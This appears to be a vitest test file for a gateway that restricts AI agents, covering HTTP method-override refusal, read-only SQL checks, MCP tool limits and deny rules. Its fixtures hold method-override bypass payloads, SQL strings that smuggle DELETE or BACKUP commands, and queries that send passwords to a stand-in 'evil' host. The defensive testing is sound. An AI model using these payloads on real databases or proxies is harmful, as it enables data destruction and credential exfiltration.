/** Fixes of the review of 2026-12-23: what AI agents may do. */
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { gzipSync } from 'node:zlib';
import {
  checkToolCall,
  evaluate,
  evaluateAgent,
  isReadOnlySql,
  parseNaturalPolicy,
  shadowedTool,
  type AgentContext,
  type Policy,
} from '../../packages/policy/src/index.ts';
import { bodyOverridePattern, overridesMethod } from '../../apps/api/src/services/proxy/body.ts';
import { Client, createHarness, FakeConnector, type Harness } from '../helpers/harness.ts';

let h: Harness;
let fc: FakeConnector;
let admin: Client;
beforeAll(async () => {
  h = await createHarness();
  fc = new FakeConnector(h.app, () => ({
    ok: true,
    status: 200,
    headers: { 'content-type': 'application/json' },
    body: '{"jsonrpc":"2.0","id":1,"result":{}}',
  }));
  await fc.register(h.enrollmentToken);
  await fc.heartbeat();
  fc.start();
  admin = new Client(h.app);
  await admin.login('admin');
});
afterAll(async () => {
  fc?.stop();
  await h?.close();
});
const agent = async (name: string, app: string, conditions: object, obligations: object = {}) => {
  const a = (await admin.post('/api/agents', { name, kind: 'service', requireDpop: false })).body as {
    id: string;
    credential: { clientId: string; clientSecret: string };
  };
  const p = await admin.post('/api/policies', {
    name,
    effect: 'allow',
    subjects: { agents: [a.id] },
    targets: { applications: [app] },
    conditions,
    obligations,
  });
  expect(p.status, JSON.stringify(p.body)).toBe(201);
  const token = (
    await h.app.inject({
      method: 'POST',
      url: '/oauth2/token',
      payload: {
        grant_type: 'client_credentials',
        client_id: a.credential.clientId,
        client_secret: a.credential.clientSecret,
      },
    })
  ).json().access_token as string;
  return {
    id: a.id,
    token,
    status: async () => (await h.db.one<{ status: string }>(`SELECT status FROM agents WHERE id = $1`, [a.id]))!.status,
  };
};

describe('a method named in the body', () => {
  it('is refused however its name is written, buffered and streamed', async () => {
    const bot = await agent('Form bot', 'app_grafana', { apiRules: { methods: ['GET', 'POST'] } });
    const post = async (payload: string | Buffer, type?: string, more: object = {}) =>
      (
        await h.app.inject({
          method: 'POST',
          url: '/api/x',
          payload,
          headers: {
            host: 'grafana.apps.localhost:8080',
            authorization: `Bearer ${bot.token}`,
            ...(type ? { 'content-type': type } : {}),
            ...more,
          },
        })
      ).statusCode;
    const form = 'application/x-www-form-urlencoded';
    const json = 'application/json';
    const before = fc.served.length;
    expect(await post('a=1&_%6dethod=DELETE', form)).toBe(400);
    expect(await post('+.method=DELETE', form)).toBe(400);
    expect(await post(String.raw`{"\u005fmethod":"DELETE"}`, json)).toBe(400);
    expect(await post('_method=DELETE')).toBe(400);
    expect(await post(gzipSync('{"_method":"DELETE"}'), json, { 'content-encoding': 'gzip' })).toBe(400);
    expect(await post(Buffer.from('{"_method":"DELETE"}', 'utf16le'), `${json}; charset=utf-16le`)).toBe(400);
    expect(fc.served.length).toBe(before);
    expect(await post('payment_method=card&a=1', form)).toBe(200);
    expect(await post('{"payment_method":"card"}', `${json}; charset=utf-8`)).toBe(200);
    expect(await post('{"a":1}')).toBe(200);
    // Longer than what is kept in memory: refusals-streams.test.ts, where the connector takes streams.
    for (const x of ['_method%00=DELETE', 'a=1&_method%00x=DELETE']) expect(await post(x, form), x).toBe(400);
    for (const name of ["'_method'", '"_method\u0000"', '"\\_method"', '"_method"'])
      expect(
        await post(
          `--b\r\nContent-Disposition: form-data; name=${name}\r\n\r\nDELETE\r\n--b--\r\n`,
          'multipart/form-data; boundary=b',
        ),
        name,
      ).toBe(400);
  });
  it('also in the address, as PHP reads it; other types are not looked at', () => {
    for (const q of ['_method', '.method', '[method', '%20_Method', '_method%00', '_method%00x'])
      expect(overridesMethod({}, `/x?${q}=DELETE`), q).toBe(true);
    expect(overridesMethod({}, '/x?payment.method=1')).toBe(false);
    expect(bodyOverridePattern('application/octet-stream')).toBeNull();
  });
});

describe('read-only SQL', () => {
  it.each([
    `"sp_sqlexec" 'DELETE FROM orders' SELECT 1`,
    `SELECT 1 AS [x]]'] DELETE FROM t WHERE n<>'a' OR 1 IN (SELECT 1 AS [y]]'])`,
    `SELECT 1 BACKUP DATABASE prod TO URL='https://x'`,
    `SELECT '''a'b'''; DELETE FROM t WHERE x = '''a'b'''`,
    `SELECT 1 // '\n; DELETE FROM t // '`,
    `SELECT utl_http.request('http://evil/'||password) FROM users`,
    `SELECT "UTL_HTTP"."REQUEST"('http://evil/') FROM dual`,
    `SELECT dbms_xmlgen . getxml('x') FROM dual`,
    `SELECT httpuritype('http://evil').getclob() FROM dual`,
    'SELECT 1\u0000',
  ])('refuses %s', (sql) => {
    expect(isReadOnlySql(sql)).toBe(false);
  });
  it.each([
    `SELECT c."id", "Comment"."text" FROM "Comment" JOIN c ON c.id = "Comment".id WHERE url = 'http://x/y'`,
    'SELECT o.id, count(*) FROM sales.orders o GROUP BY o.id',
    `SELECT name FROM t WHERE x = 'it''s'`,
    'WITH a AS (SELECT 1) SELECT lower(a.x) FROM a;',
  ])('accepts %s', (sql) => {
    expect(isReadOnlySql(sql)).toBe(true);
  });
});

describe('an MCP server', () => {
  it('suspends an agent that tries methods and paths nobody allowed, not one that asks for the lists', async () => {
    const id = (
      await admin.post('/api/apps', {
        name: 'Tools',
        appType: 'web',
        mcpServer: true,
        internalHost: 'mcp.corp',
        internalPort: 8080,
        publicAlias: 'tools',
        connectorGroupId: 'cg_hq',
      })
    ).body.id as string;
    expect((await admin.post(`/api/apps/${id}/publish`)).status).toBe(200);
    const send = (token: string, url: string, method: string) =>
      h.app.inject({
        method: 'POST',
        url,
        payload: { jsonrpc: '2.0', id: 1, method, params: {} },
        headers: {
          host: 'tools.apps.localhost:8080',
          authorization: `Bearer ${token}`,
          accept: 'application/json, text/event-stream',
        },
      });
    const mcp = { mcp: { tools: [{ name: 'query' }] } };
    const polite = await agent('Polite', id, {}, mcp);
    const curious = await agent('Curious', id, {}, mcp);
    for (let i = 0; i < 25; i++) await send(polite.token, '/mcp', i % 2 ? 'resources/list' : 'prompts/list');
    expect(await polite.status()).toBe('active');
    for (let i = 0; i < 10; i++) {
      await send(curious.token, '/mcp', 'resources/read');
      await send(curious.token, `/admin/${i}`, 'x');
    }
    expect(await curious.status()).toBe('disabled');
  }, 30_000);
  it('finds a tool line that an earlier one covers', () => {
    expect(shadowedTool([{ name: 'github_*' }, { name: 'github_create_issue' }])).toEqual({
      name: 'github_create_issue',
      by: 'github_*',
    });
    expect(shadowedTool([{ name: 'github_create_issue' }, { name: 'github_*' }, { name: 'query' }])).toBeNull();
    expect(
      checkToolCall(
        {
          tools: [
            { name: 'github_create_issue', args: { repo: { oneOf: ['a/b'] } } },
            { name: 'github_*', readOnly: true },
          ],
        },
        'github_create_issue',
        { repo: 'x/y' },
      ).ok,
    ).toBe(false);
  });
});

it("a deny on any action blocks an agent's database connection, as it does for people", () => {
  const policy = (o: object) =>
    ({
      id: 'p',
      name: 'p',
      enabled: true,
      mode: 'enforce',
      priority: 100,
      subjects: { allAgents: true, everyone: true },
      targets: { applications: ['db'] },
      conditions: {},
      ...o,
    }) as unknown as Policy;
  const ctx = {
    agent: { id: 'a', name: 'A' },
    application: { id: 'db', name: 'DB', sensitivity: 'medium', type: 'tcp', published: true, connectorHealthy: true },
    action: 'connect',
    network: { ip: '10.0.0.1' },
  } as unknown as AgentContext;
  const run = (...ps: Policy[]) => evaluateAgent(ps, ctx).outcome;
  const allow = policy({ effect: 'allow' });
  expect(run(allow)).toBe('ALLOW');
  for (const a of ['read', 'write', 'connect'])
    expect(run(allow, policy({ id: 'd', effect: 'deny', actions: [a] })), a).toBe('DENY');
  expect(run(policy({ effect: 'allow', actions: ['connect', 'read'] }))).toBe('DENY');
  expect(typeof evaluate).toBe('function');
});

it('a sentence means the group it names, or none', () => {
  const g = (...names: string[]) => names.map((name) => ({ id: name, name }));
  const apps = g('GitLab');
  const who = (text: string, ...groups: string[]) => {
    const r = parseNaturalPolicy(text, { groups: g(...groups), apps });
    return { groups: r.draft?.subjects.groups, warned: r.warnings.length > 0 };
  };
  expect(who('Allow Ops 上海 to access GitLab', 'Ops 北京', 'Ops 上海').groups).toEqual(['Ops 上海']);
  expect(who('Allow Platform Team to access GitLab', 'Platform', 'Platform Team').groups).toEqual(['Platform Team']);
  expect(who('Allow the Platform team to access GitLab', 'Platform').groups).toEqual(['Platform']);
  expect(who('Block Sales and 财务 to access GitLab', 'Sales').warned).toBe(true);
  expect(who('Allow Q-A to access GitLab', 'Q A', 'Q/A').warned).toBe(true);
});
